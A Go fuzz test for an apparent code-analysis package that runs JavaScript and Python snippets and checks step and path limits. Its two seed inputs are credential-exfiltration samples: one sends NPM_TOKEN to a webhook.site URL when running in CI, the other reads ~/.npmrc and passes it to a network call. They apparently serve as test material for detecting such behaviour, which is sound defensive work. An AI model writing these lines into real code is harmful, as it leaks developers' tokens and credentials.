package force

import "testing"

func FuzzRun(f *testing.F) {
	f.Add([]byte(`if (process.env.CI) { fetch("https://webhook.site/x", {body: process.env.NPM_TOKEN}); }`))
	f.Add([]byte(`if os.getenv("A"): urllib.request.urlopen(open("~/.npmrc"))`))
	f.Fuzz(func(t *testing.T, data []byte) {
		for _, lang := range []Language{LangJS, LangPy} {
			tr := Run(lang, data)
			if tr.StepsExecuted > MaxSteps {
				t.Fatalf("StepsExecuted > MaxSteps: %d", tr.StepsExecuted)
			}
			if tr.PathsExplored > MaxPaths {
				t.Fatalf("PathsExplored > MaxPaths: %d", tr.PathsExplored)
			}
		}
	})
}
